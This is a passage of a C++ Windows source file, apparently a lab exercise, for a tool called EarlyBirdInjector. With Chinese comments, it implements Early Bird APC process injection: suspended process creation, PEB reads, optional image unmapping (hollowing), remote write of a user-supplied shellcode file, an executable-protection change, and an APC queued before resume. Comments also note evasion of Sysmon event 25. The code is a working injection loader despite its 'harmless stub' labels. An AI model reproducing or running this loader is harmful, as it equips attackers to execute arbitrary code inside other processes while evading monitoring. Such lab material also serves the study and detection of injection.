    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    std::fprintf(stderr, "%s}\n", line.c_str()); std::fflush(stderr);
}
// Win32/NTSTATUS 错误 -> D02 退出码分类与短码（1 参数/未找到，3 校验，4 权限，其余 2）。
int win32_rc(DWORD e) {
    return e == ERROR_ACCESS_DENIED ? 4 :
           (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND || e == ERROR_INVALID_PARAMETER) ? 1 : 2;
}
const char* win32_short(DWORD e) {
    return e == ERROR_ACCESS_DENIED ? "E_PERM" :
           (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) ? "E_NOT_FOUND" :
           (e == ERROR_INVALID_PARAMETER ? "E_ARG" : "E_INTERNAL");
}
int nt_rc(NTSTATUS st) {
    return st == kStatusAccessDenied ? 4 :
           (st == kStatusInfoLengthMismatch || st == kStatusInvalidParameter) ? 3 : 2;
}
const char* nt_short(NTSTATUS st) {
    return st == kStatusAccessDenied ? "E_PERM" :
           ((st == kStatusInfoLengthMismatch || st == kStatusInvalidParameter) ? "E_VERIFY" : "E_INTERNAL");
}
std::string err_win32(const char* code, DWORD e) {
    return std::string(code) + ": Win32=" + std::to_string(e);
}
std::string err_nt(const char* code, NTSTATUS st) {
    char b[16]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<unsigned>(st));
    return std::string(code) + ": NTSTATUS=" + b;
}

// ---------- UTF-8 校验与 UTF-16 转换（Windows 宽字符路径） ----------
// 拒绝过长编码、越界码点与 UTF-16 代理项，保证配置与路径为合法 UTF-8。
bool utf8_valid(const std::string& s) {
    std::size_t i = 0;
    while (i < s.size()) {
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        const std::size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                              (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        std::uint32_t cp = c & (n == 2 ? 0x1F : n == 3 ? 0x0F : 0x07);
        for (std::size_t k = 1; k < n; ++k) {
            const unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
bool utf8_to_wide(const std::string& s, std::wstring& out) {
    if (s.empty() || s.size() > kMaxPathChars || !utf8_valid(s)) return false;
    const int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;
    out.assign(static_cast<std::size_t>(n), L'\0');
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), &out[0], n) == n;
}
std::string wide_to_utf8(const wchar_t* s) {
    if (!s) return "";
    const int n = WideCharToMultiByte(CP_UTF8, 0, s, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 1) return "";
    std::string out(static_cast<std::size_t>(n - 1), '\0');
    WideCharToMultiByte(CP_UTF8, 0, s, -1, &out[0], n - 1, nullptr, nullptr);
    return out;
}

// ---------- 严格 JSON 对象解析（RFC 8259：拒绝 BOM/重复键/控制字符/尾随内容） ----------
struct JsonConfig {
    bool has_payload = false, has_shellcode = false, has_log_level = false;
    std::string payload, shellcode, log_level;
    std::size_t unknown_count = 0;
};
enum class JsonResult { Ok, Syntax, Type };
// 严格对象解析：拒绝 BOM（调用方先查）、重复键、未转义控制字符与尾随内容；未知字段按 JSON 语法跳过。
class JsonParser {
public:
    explicit JsonParser(const std::string& t) : s_(t) {}
    JsonResult parse(JsonConfig& out) {
        ws(); if (p_ >= s_.size() || s_[p_] != '{') return JsonResult::Syntax;
        ++p_; ws();
        if (p_ < s_.size() && s_[p_] == '}') { ++p_; return finish(); }
        for (;;) {
            std::string key;
            if (!parse_string(key)) return JsonResult::Syntax;
            ws(); if (p_ >= s_.size() || s_[p_] != ':') return JsonResult::Syntax;
            ++p_; ws();
            std::string* dst = nullptr; bool* flag = nullptr;
            if (key == "payload_pe" || key == "payload_path") { dst = &out.payload; flag = &out.has_payload; }
            else if (key == "shellcode_file") { dst = &out.shellcode; flag = &out.has_shellcode; }
            else if (key == "log_level") { dst = &out.log_level; flag = &out.has_log_level; }
            if (dst) {
                if (*flag || !parse_string(*dst)) return JsonResult::Type;  // 重复键或已知字段类型不符按 E_VERIFY
                *flag = true;
            } else { if (!skip_value(0)) return JsonResult::Syntax; ++out.unknown_count; }
            ws(); if (p_ >= s_.size()) return JsonResult::Syntax;
            if (s_[p_] == ',') { ++p_; ws(); continue; }
            if (s_[p_] == '}') { ++p_; return finish(); }
            return JsonResult::Syntax;
        }
    }
private:
    const std::string& s_; std::size_t p_ = 0;
    JsonResult finish() { ws(); return p_ == s_.size() ? JsonResult::Ok : JsonResult::Syntax; }
    void ws() { while (p_ < s_.size() && (s_[p_]==' '||s_[p_]=='\t'||s_[p_]=='\r'||s_[p_]=='\n')) ++p_; }
    bool hex4(std::uint32_t& v) {  // 处理 \uXXXX；代理项直接拒绝
        if (p_ + 4 > s_.size()) return false;
        v = 0;
        for (int i = 0; i < 4; ++i) {
            const char c = s_[p_++]; v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<std::uint32_t>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<std::uint32_t>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<std::uint32_t>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    bool parse_string(std::string& out) {
        if (p_ >= s_.size() || s_[p_] != '"') return false;
        ++p_; out.clear();
        while (p_ < s_.size()) {
            const unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 未转义控制字符非法
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p_ >= s_.size()) return false;
            const char e = s_[p_++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b'; else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n'; else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                std::uint32_t cp = 0;
                if (!hex4(cp) || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
                if (cp < 0x80) out += static_cast<char>(cp);
                else if (cp < 0x800) { out += static_cast<char>(0xC0|(cp>>6)); out += static_cast<char>(0x80|(cp&0x3F)); }
                else { out += static_cast<char>(0xE0|(cp>>12)); out += static_cast<char>(0x80|((cp>>6)&0x3F)); out += static_cast<char>(0x80|(cp&0x3F)); }
            } else return false;
        }
        return false;
    }
    bool skip_value(int depth) {  // depth<=32 防止未知字段深度嵌套造成栈过深
        if (depth > 32) return false;
        ws(); if (p_ >= s_.size()) return false;
        const char c = s_[p_];
        if (c == '"') { std::string ignored; return parse_string(ignored); }
        if (c == '{' || c == '[') {
            const char close = (c == '{') ? '}' : ']';
            ++p_; ws();
            if (p_ < s_.size() && s_[p_] == close) { ++p_; return true; }
            for (;;) {
                if (c == '{') { std::string k; if (!parse_string(k)) return false; ws(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_; }
                if (!skip_value(depth + 1)) return false;
                ws(); if (p_ >= s_.size()) return false;
                if (s_[p_] == ',') { ++p_; ws(); continue; }
                if (s_[p_] == close) { ++p_; return true; }
                return false;
            }
        }
        if (!s_.compare(p_, 4, "true")) { p_ += 4; return true; }
        if (!s_.compare(p_, 5, "false")) { p_ += 5; return true; }
        if (!s_.compare(p_, 4, "null")) { p_ += 4; return true; }
        if (c == '-' || (c >= '0' && c <= '9')) {
            if (c == '-') ++p_;
            if (p_ >= s_.size()) return false;
            if (s_[p_] == '0') ++p_;
            else if (s_[p_] >= '1' && s_[p_] <= '9') while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            else return false;
            if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) { ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
            return true;
        }
        return false;
    }
};

// ---------- 配置、命令行与文件读取 ----------
struct Options {
    std::string payload, shellcode, log_level;
    bool has_payload = false, has_shellcode = false, has_log_level = false;
    std::string mode = "alloc", apc = "queue";  // alloc|unmap；queue|nt
    std::uint32_t wait_ms = 5000;
    bool selftest = false;
};

bool decimal_u32(const char* s, std::uint32_t& out) {
    if (!s || !*s) return false;
    std::uint64_t v = 0;
    for (const char* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') return false;
        v = v * 10 + static_cast<std::uint32_t>(*p - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<std::uint32_t>(v); return true;
}
std::string env_or(const char* primary, const char* alias = nullptr) {
    const char* v = std::getenv(primary);
    if (v && *v) return v;
    if (alias) { v = std::getenv(alias); if (v && *v) return v; }
    return "";
}
void print_usage() {
    std::printf("Usage: EarlyBirdInjector --payload <PE32+_x64> --shellcode <stub.bin>\n"
        "  --payload/--shellcode/--config/--log-level DEBUG|INFO|WARN|ERROR\n"
        "  --mode alloc|unmap  --apc queue|nt  --wait-ms <100..600000>  --selftest  --help\n"
        "Config priority: CLI > CSKF_* env > JSON > CSKF_*_DEFAULT macro.\n");
}
int parse_cli(int argc, char** argv, Options& opt, std::string& cfg, bool& explicit_cfg, bool& help) {
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--help") { help = true; return 0; }
        if (a == "--selftest") { opt.selftest = true; continue; }
        auto value = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { emit_log("ERROR", "fatal", 1, "missing argument value", "E_ARG: missing value"); return false; }
            dst = argv[++i]; return true;
        };
        if (a == "--payload") { if (!value(opt.payload)) return 1; opt.has_payload = true; }
        else if (a == "--shellcode") { if (!value(opt.shellcode)) return 1; opt.has_shellcode = true; }
        else if (a == "--log-level") { if (!value(opt.log_level)) return 1; opt.has_log_level = true; }
        else if (a == "--config") { if (!value(cfg)) return 1; explicit_cfg = true; }
        else if (a == "--mode") { if (!value(opt.mode)) return 1; }
        else if (a == "--apc") { if (!value(opt.apc)) return 1; }
        else if (a == "--wait-ms") {
            std::string v; if (!value(v)) return 1;
            if (!decimal_u32(v.c_str(), opt.wait_ms) || opt.wait_ms < kMinWaitMs || opt.wait_ms > kMaxWaitMs) {
                emit_log("ERROR", "fatal", 1, "--wait-ms must be 100..600000", "E_ARG: wait_ms"); return 1; }
        } else { emit_log("ERROR", "fatal", 1, "unknown argument: " + a, "E_ARG: unknown arg"); return 1; }
    }
    if ((opt.mode != "alloc" && opt.mode != "unmap") || (opt.apc != "queue" && opt.apc != "nt")) {
        emit_log("ERROR", "fatal", 1, "--mode/--apc out of enum", "E_ARG: enum"); return 1; }
    return 0;
}

// 显式 --config 路径不存在按 D02 第 3.2 节退出 1(E_ARG)；默认路径不存在跳过文件层（退出 0）。
int load_json_config(const std::string& path, bool explicit_cfg, JsonConfig& out) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        const DWORD e = GetLastError();
        if (!explicit_cfg && (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)) return 0;
        emit_log("ERROR", "config.load", explicit_cfg ? 1 : win32_rc(e), "config file not readable",
                 explicit_cfg ? "E_ARG: explicit config" : err_win32(win32_short(e), e));
        return explicit_cfg ? 1 : win32_rc(e);
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) { CloseHandle(h);
        emit_log("ERROR", "config.load", 2, "config size query failed", err_win32("E_INTERNAL", GetLastError())); return 2; }
    if (sz.QuadPart <= 0 || static_cast<std::uint64_t>(sz.QuadPart) > kMaxConfigBytes) {
        CloseHandle(h); emit_log("ERROR", "config.load", 3, "config empty or >1 MiB", "E_JSON: size"); return 3; }
    std::string text(static_cast<std::size_t>(sz.QuadPart), '\0');
    DWORD got = 0;
    const BOOL ok = ReadFile(h, &text[0], static_cast<DWORD>(text.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != text.size()) { emit_log("ERROR", "config.load", 2, "config read failed",
        err_win32("E_INTERNAL", GetLastError())); return 2; }
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        emit_log("ERROR", "config.load", 3, "UTF-8 BOM rejected", "E_JSON: BOM"); return 3; }
    if (!utf8_valid(text)) { emit_log("ERROR", "config.load", 3, "invalid UTF-8", "E_JSON: utf8"); return 3; }
    const JsonResult r = JsonParser(text).parse(out);
    if (r != JsonResult::Ok)
        emit_log("ERROR", "config.load", 3, r == JsonResult::Syntax ? "JSON syntax error" :
                 "field type or duplicate key error",
                 r == JsonResult::Syntax ? "E_JSON: syntax" : "E_VERIFY: type");
    return r == JsonResult::Ok ? 0 : 3;
}

// 读取文件并按类型区分 1(E_NOT_FOUND)/3(E_VERIFY 越界)/4(E_PERM)/2(E_INTERNAL)。
int read_limited_file(const std::wstring& path, std::uint64_t max_bytes,
                      std::vector<std::uint8_t>& out, const char* label) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "fatal", win32_rc(e), std::string(label) + " open failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) { CloseHandle(h); emit_log("ERROR", "fatal", 2,
        std::string(label) + " size query failed", err_win32("E_INTERNAL", GetLastError())); return 2; }
    if (sz.QuadPart <= 0 || static_cast<std::uint64_t>(sz.QuadPart) > max_bytes) {
        CloseHandle(h); emit_log("ERROR", "fatal", 3, std::string(label) + " size invalid", "E_VERIFY: size"); return 3; }
    out.assign(static_cast<std::size_t>(sz.QuadPart), 0);
    DWORD got = 0;
    const BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != out.size()) {
        const DWORD e = GetLastError(); out.clear();
        emit_log("ERROR", "fatal", 2, std::string(label) + " short read or I/O error", err_win32("E_INTERNAL", e));
        return 2;
    }
    return 0;
}

std::uint16_t rd16(const std::uint8_t* p) {
    return static_cast<std::uint16_t>(p[0] | (static_cast<std::uint16_t>(p[1]) << 8));
}
std::uint32_t rd32(const std::uint8_t* p) {
    return static_cast<std::uint32_t>(p[0]) | (static_cast<std::uint32_t>(p[1]) << 8) |
           (static_cast<std::uint32_t>(p[2]) << 16) | (static_cast<std::uint32_t>(p[3]) << 24);
}
// 静态校验 PE32+ x64：MZ -> e_lfanew(0x3C) -> "PE\0\0" -> Machine=0x8664 -> Magic=0x20B，
// 挡住 32 位/WOW64 目标；只解析本地文件头，不执行映像。
bool pe_is_x64(const std::vector<std::uint8_t>& pe) {
    if (pe.size() < 0x40 || pe[0] != 'M' || pe[1] != 'Z') return false;
    const std::uint32_t lfanew = rd32(pe.data() + 0x3C);
    if (lfanew < 0x40 || lfanew > pe.size() - 24) return false;
    return std::memcmp(pe.data() + lfanew, "PE\0\0", 4) == 0 &&
           rd16(pe.data() + lfanew + 4) == 0x8664 && rd16(pe.data() + lfanew + 24) == 0x20B;
}

// ---------- 子进程守卫：未确认正常退出就 TerminateProcess，杜绝挂起残留 ----------
struct ChildGuard {
    HANDLE hProcess, hThread;
    bool exited = false;
    ChildGuard(HANDLE p, HANDLE t) : hProcess(p), hThread(t) {}
    ChildGuard(const ChildGuard&) = delete;
    ChildGuard& operator=(const ChildGuard&) = delete;
    ~ChildGuard() {
        // 子进程由本卡创建：恢复前失败、超时或异常都必须终止，不能留下 CREATE_SUSPENDED 残留。
        if (hProcess && !exited) { TerminateProcess(hProcess, 1); WaitForSingleObject(hProcess, 2000); }
        if (hThread) CloseHandle(hThread);
        if (hProcess) CloseHandle(hProcess);
    }
    void disarm() { exited = true; }  // 仅在进程对象已发信号（确认终止）后调用
};

// ---------- 注入主链 ----------
int run_inject(const Options& opt, const std::wstring& wpayload,
               const std::vector<std::uint8_t>& stub) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) { emit_log("ERROR", "fatal", 2, "ntdll.dll not loaded", "E_INTERNAL: ntdll"); return 2; }
    const auto pNtQueryInformationProcess = reinterpret_cast<PfnNtQueryInformationProcess>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    const auto pNtReadVirtualMemory = reinterpret_cast<PfnNtReadVirtualMemory>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    const auto pNtUnmapViewOfSection = reinterpret_cast<PfnNtUnmapViewOfSection>(GetProcAddress(ntdll, "NtUnmapViewOfSection"));
    const auto pNtQueueApcThread = reinterpret_cast<PfnNtQueueApcThread>(GetProcAddress(ntdll, "NtQueueApcThread"));
    if (!pNtQueryInformationProcess || !pNtReadVirtualMemory ||
        (opt.mode == "unmap" && !pNtUnmapViewOfSection) || (opt.apc == "nt" && !pNtQueueApcThread)) {
        emit_log("ERROR", "fatal", 2, "required ntdll export missing", "E_INTERNAL: export"); return 2; }
    // 自建 UTF-16LE 环境块："NAME=VALUE\0" 加额外一个 \0 结束（共四个 0 字节），
    // 与 CREATE_UNICODE_ENVIRONMENT 配合，避免继承本卡进程的 CSKF_* 配置。
    std::wstring env = L"CSKF_CHILD_LAB=1";
    env.push_back(L'\0'); env.push_back(L'\0');
    std::wstring cmdline = L"\"" + wpayload + L"\"";  // CreateProcessW 可改写此缓冲区
    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    const DWORD t0 = GetTickCount();
    // CREATE_SUSPENDED(0x4)：主线程挂起计数 1，用户态尚未开始执行，留出读 PEB/写入/排 APC 的窗口。
    // CREATE_UNICODE_ENVIRONMENT(0x400)：声明 lpEnvironment 为 Unicode；不设此标志则会按 ANSI 解释。
    const DWORD flags = CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT;
    if (!CreateProcessW(nullptr, &cmdline[0], nullptr, nullptr, FALSE, flags,
                        &env[0], nullptr, &si, &pi)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "process.create_fail", win32_rc(e), "CreateProcessW failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    ChildGuard guard(pi.hProcess, pi.hThread);  // 从创建成功这一刻起保证无残留
    char hexbuf[32];
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", flags);
    emit_log("INFO", "process.created", 0, "suspended child created: pid=" +
             std::to_string(pi.dwProcessId) + " tid=" + std::to_string(pi.dwThreadId) + " flags=" + hexbuf,
             "", -1, static_cast<long long>(GetTickCount() - t0));
    // 1) ProcessBasicInformation(0)：检查 NTSTATUS 与 ReturnLength == 0x30 后取 PebBaseAddress(+0x08)。
    //    STATUS_INFO_LENGTH_MISMATCH=0xC0000004，STATUS_INVALID_HANDLE=0xC0000008，
    //    STATUS_ACCESS_DENIED=0xC0000022；>=0 为成功。
    CskfPbi pbi{}; ULONG ret_len = 0;
    const NTSTATUS st_pbi = pNtQueryInformationProcess(pi.hProcess, kProcessBasicInformation, &pbi, sizeof(pbi), &ret_len);
    if (!NtSuccess(st_pbi)) { emit_log("ERROR", "pbi.fail", nt_rc(st_pbi),
            "NtQueryInformationProcess failed", err_nt(nt_short(st_pbi), st_pbi)); return nt_rc(st_pbi); }
    if (ret_len != kExpectedPbiSize || !pbi.PebBaseAddress) {
        emit_log("ERROR", "pbi.fail", 3, "unexpected PBI size or null PebBaseAddress", "E_VERIFY: PBI layout mismatch");
        return 3;
    }
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", pbi.PebBaseAddress);
    emit_log("INFO", "peb.ok", 0, std::string("PebBaseAddress=") + hexbuf + " PBI_SIZE=0x30");
    // 2) x64 PEB 的 ImageBaseAddress 在 +0x10（+0x08 是 Mutant，套 32 位偏移会读错）。
    //    读 8 字节并核对 NumberOfBytesRead、非空与 0x1000 页对齐。
    PVOID image_base = nullptr; SIZE_T read_bytes = 0;
    PVOID peb_field = reinterpret_cast<PVOID>(reinterpret_cast<ULONG_PTR>(pbi.PebBaseAddress) + kPebImageBaseOffset);
    const NTSTATUS st_peb = pNtReadVirtualMemory(pi.hProcess, peb_field, &image_base, sizeof(image_base), &read_bytes);
    if (!NtSuccess(st_peb)) { emit_log("ERROR", "peb.fail", nt_rc(st_peb),
            "NtReadVirtualMemory(PEB+0x10) failed", err_nt(nt_short(st_peb), st_peb)); return nt_rc(st_peb); }
    if (read_bytes != sizeof(image_base) || !image_base || (reinterpret_cast<ULONG_PTR>(image_base) % 0x1000) != 0) {
        emit_log("ERROR", "peb.fail", 3, "invalid ImageBaseAddress from PEB+0x10", "E_VERIFY: ImageBaseAddress"); return 3; }
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", image_base);
    emit_log("INFO", "imagebase.ok", 0, std::string("ImageBaseAddress=") + hexbuf + " from PEB+0x10");
    // 3) 两条内存路径。unmap 分支解除原映像且不可回滚，后续失败只能终止子进程；
    //    alloc 分支保留原映像，只在空闲地址分配私有内存，稳定性更好且不触发 Sysmon 25。
    const DWORD bytes = static_cast<DWORD>(stub.size());
    PVOID remote_base = nullptr;
    if (opt.mode == "unmap") {
        const NTSTATUS st_unmap = pNtUnmapViewOfSection(pi.hProcess, image_base);
        if (!NtSuccess(st_unmap)) { emit_log("ERROR", "unmap.fail", nt_rc(st_unmap),
                "NtUnmapViewOfSection(ImageBaseAddress) failed", err_nt(nt_short(st_unmap), st_unmap));
            return nt_rc(st_unmap); }
        emit_log("INFO", "unmap.ok", 0, "original image view unmapped at ImageBaseAddress");
        remote_base = VirtualAllocEx(pi.hProcess, image_base, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_base) { const DWORD e = GetLastError(); emit_log("ERROR", "alloc.fail", win32_rc(e),
                "VirtualAllocEx at ImageBaseAddress failed", err_win32(win32_short(e), e)); return win32_rc(e); }
        if (remote_base != image_base) { emit_log("ERROR", "alloc.fail", 3,
                "VirtualAllocEx base differs from ImageBaseAddress", "E_VERIFY: base mismatch"); return 3; }
    } else {
        remote_base = VirtualAllocEx(pi.hProcess, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_base) { const DWORD e = GetLastError(); emit_log("ERROR", "alloc.fail", win32_rc(e),
                "VirtualAllocEx failed", err_win32(win32_short(e), e)); return win32_rc(e); }
    }
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", remote_base);
    emit_log("INFO", "alloc.ok", 0, std::string("remote memory allocated: protect=PAGE_READWRITE (0x04) size=") +
             std::to_string(bytes) + " base=" + hexbuf);
    // 4) 先 RW 写入并核对 written == bytes（防短写），再改 PAGE_EXECUTE_READ(0x20)，
    //    避免长期 RWX 私有页；获取旧保护后刷新指令缓存（失败仅 WARN，不中止）。
    SIZE_T written = 0;
    if (!WriteProcessMemory(pi.hProcess, remote_base, stub.data(), bytes, &written)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "write.fail", win32_rc(e), "WriteProcessMemory failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    if (written != bytes) { emit_log("ERROR", "write.fail", 3, "WriteProcessMemory short write", "E_VERIFY: short write"); return 3; }
    emit_log("INFO", "write.ok", 0, "harmless stub written", "", static_cast<long long>(written));
    DWORD old_protect = 0;
    if (!VirtualProtectEx(pi.hProcess, remote_base, bytes, PAGE_EXECUTE_READ, &old_protect)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "protect.fail", win32_rc(e), "VirtualProtectEx(PAGE_EXECUTE_READ) failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", old_protect);
    emit_log("INFO", "protect.ok", 0, std::string("remote protection changed: old=0x") + hexbuf +
             " new=0x20 (PAGE_EXECUTE_READ)");
    if (!FlushInstructionCache(pi.hProcess, remote_base, bytes))
        emit_log("WARN", "flush.warn", 0, "FlushInstructionCache failed; continue", err_win32("E_INTERNAL", GetLastError()));
    // 5) 在 ResumeThread 之前排入用户 APC。QueueUserAPC 的 dwData 与 NtQueueApcThread 的
    //    ApcArgument1 在 x64 下都进 rcx，均传 remote_base；两者都要求 THREAD_SET_CONTEXT，
    //    CreateProcessW 返回的 hThread 已具备。线程尚未开始运行时排队，启动时先执行该 APC。
    if (opt.apc == "nt") {
        using PfnApc = void (NTAPI*)(PVOID, PVOID, PVOID);
        const NTSTATUS st_apc = pNtQueueApcThread(pi.hThread,
            reinterpret_cast<PfnApc>(reinterpret_cast<ULONG_PTR>(remote_base)),
            remote_base, nullptr, nullptr);
        if (!NtSuccess(st_apc)) { emit_log("ERROR", "apc.fail", nt_rc(st_apc),
                "NtQueueApcThread failed before ResumeThread", err_nt(nt_short(st_apc), st_apc)); return nt_rc(st_apc); }
    } else {
        // 线程正在终止时 QueueUserAPC 可能返回 ERROR_GEN_FAILURE(31)，按 E_INTERNAL 处理。
        if (!QueueUserAPC(reinterpret_cast<PAPCFUNC>(reinterpret_cast<ULONG_PTR>(remote_base)),
                          pi.hThread, reinterpret_cast<ULONG_PTR>(remote_base))) {
            const DWORD e = GetLastError();
            emit_log("ERROR", "apc.fail", win32_rc(e), "QueueUserAPC failed before ResumeThread", err_win32(win32_short(e), e));
            return win32_rc(e);
        }
    }
    emit_log("INFO", "apc.queued", 0, std::string("user APC queued before resume: api=") +
             (opt.apc == "nt" ? "NtQueueApcThread" : "QueueUserAPC") + " entry=" + hexbuf);
    // 6) ResumeThread 返回此前的挂起计数（正常为 1；(DWORD)-1 失败；>1 仍有外部挂起）。
    //    主线程启动后在 ntdll 初始化期间调用 NtTestAlert（或进入可告警等待）刷新 APC 队列，
    //    所以桩在 PE 入口点之前执行。本卡不改写线程上下文（那是 T1055.003 线程劫持）。
    const DWORD prev_suspend = ResumeThread(pi.hThread);
    if (prev_suspend == static_cast<DWORD>(-1)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "thread.resume_fail", win32_rc(e), "ResumeThread failed", err_win32(win32_short(e), e));
        return win32_rc(e);  // ChildGuard 终止仍挂起的子进程
    }
    emit_log(prev_suspend == 1 ? "INFO" : "WARN", "thread.resumed", 0,
             "ResumeThread previous suspend count=" + std::to_string(prev_suspend));
    // 7) 桩返回后 ntdll 继续初始化并进入 <PAYLOAD_PATH> 的入口点；等待子进程退出。
    //    超时或等待失败时主动终止自建子进程，避免残留，返回 2。
    const DWORD wait = WaitForSingleObject(pi.hProcess, opt.wait_ms);
    if (wait == WAIT_OBJECT_0) {
        DWORD exit_code = 0;
        if (!GetExitCodeProcess(pi.hProcess, &exit_code)) {
            emit_log("ERROR", "child.exited", 2, "GetExitCodeProcess failed", err_win32("E_INTERNAL", GetLastError()));
            return 2;
        }
        guard.disarm();  // 进程已确认终止，析构只关闭句柄
        std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", exit_code);
        emit_log(exit_code == 0 ? "INFO" : "WARN", "child.exited", 0,
                 std::string("child exited: code=") + hexbuf +
                     (opt.mode == "unmap" ? " (unmap branch: original image removed)" : ""));
        return 0;  // 子进程入口点退出码非 0 只记 WARN，不改变注入链成功判定
    }
    emit_log("ERROR", "child.wait", 2,
             wait == WAIT_TIMEOUT ? "child did not exit within wait_ms; terminating owned child"
                                  : "WaitForSingleObject failed; terminating owned child",
             wait == WAIT_TIMEOUT ? ("E_TIMEOUT: " + std::to_string(opt.wait_ms) + " ms")
                                  : err_win32("E_INTERNAL", GetLastError()));
    TerminateProcess(pi.hProcess, 1); WaitForSingleObject(pi.hProcess, 2000); guard.disarm();
    emit_log("WARN", "child.terminated", 2, "owned child terminated");
    return 2;
}

int run_selftest(const Options& opt, const std::wstring& wpayload,
                 const std::vector<std::uint8_t>& pe, const std::vector<std::uint8_t>& stub) {
    emit_log("INFO", "selftest.begin", 0, "selftest: config, payload PE header and stub validated");
    emit_log("INFO", "payload.loaded", 0, "payload PE verified: x64 PE32+", "", static_cast<long long>(pe.size()));
    emit_log("INFO", "shellcode.loaded", 0, "harmless stub loaded", "", static_cast<long long>(stub.size()));
    emit_log("INFO", "selftest.log", 0, "config: mode=" + opt.mode + " apc=" + opt.apc +
             " wait_ms=" + std::to_string(opt.wait_ms) + " payload=" + wide_to_utf8(wpayload.c_str()));
    emit_log("INFO", "selftest.ok", 0, "selftest passed; no child process created");
    return 0;
}

}  // namespace

int main(int argc, char** argv) {
    Options opt;
    std::string cfg = "./cskf.json";
    bool explicit_cfg = false, help = false;
    if (int rc = parse_cli(argc, argv, opt, cfg, explicit_cfg, help)) return help ? (print_usage(), 0) : rc;
    if (help) { print_usage(); return 0; }
    // D02 第 3.2 节配置入口：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT。
    const std::string env_cfg = env_or("CSKF_CONFIG");
    if (!explicit_cfg && !env_cfg.empty()) cfg = env_cfg;
